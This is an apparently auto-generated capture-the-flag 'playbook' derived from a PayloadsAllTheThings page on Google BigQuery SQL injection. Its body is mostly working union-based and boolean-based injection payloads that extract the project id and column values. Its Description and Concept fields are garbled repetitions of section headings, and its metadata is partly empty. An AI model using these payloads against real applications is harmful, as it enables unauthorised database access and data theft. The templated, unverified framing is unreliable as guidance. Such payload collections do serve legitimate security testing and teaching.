# Google BigQuery SQL Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E415DCC161239D2A`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: SQL Injection/BigQuery Injection.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/SQL%20Injection/BigQuery%20Injection.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Detection BigQuery Comment BigQuery Union Based BigQuery Error Based BigQuery Boolean Based BigQuery Time Based References

## Concept

Detection BigQuery Comment BigQuery Union Based BigQuery Error Based BigQuery Boolean Based BigQuery Time Based References

## Objective

Reproduce the documented solution for Google BigQuery SQL Injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- BigQuery Union Based
- BigQuery Boolean Based

## Phases

### analysis: BigQuery Union Based

Perform the documented BigQuery Union Based step.

```bash
UNION ALL SELECT (SELECT @@project_id),1,1,1,1,1,1)) AS T1 GROUP BY column_name#
true) GROUP BY column_name LIMIT 1 UNION ALL SELECT (SELECT 'asd'),1,1,1,1,1,1)) AS T1 GROUP BY column_name#
true) GROUP BY column_name LIMIT 1 UNION ALL SELECT (SELECT @@project_id),1,1,1,1,1,1)) AS T1 GROUP BY column_name#
' GROUP BY column_name UNION ALL SELECT column_name,1,1 FROM  (select column_name AS new_name from `project_id.dataset_name.table_name`) AS A GROUP BY column_name#
```

### analysis: BigQuery Boolean Based

Perform the documented BigQuery Boolean Based step.

```bash
' WHERE SUBSTRING((select column_name from `project_id.dataset_name.table_name` limit 1),1,1)='A'#
```

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `SQL Injection/BigQuery Injection.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/SQL%20Injection/BigQuery%20Injection.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
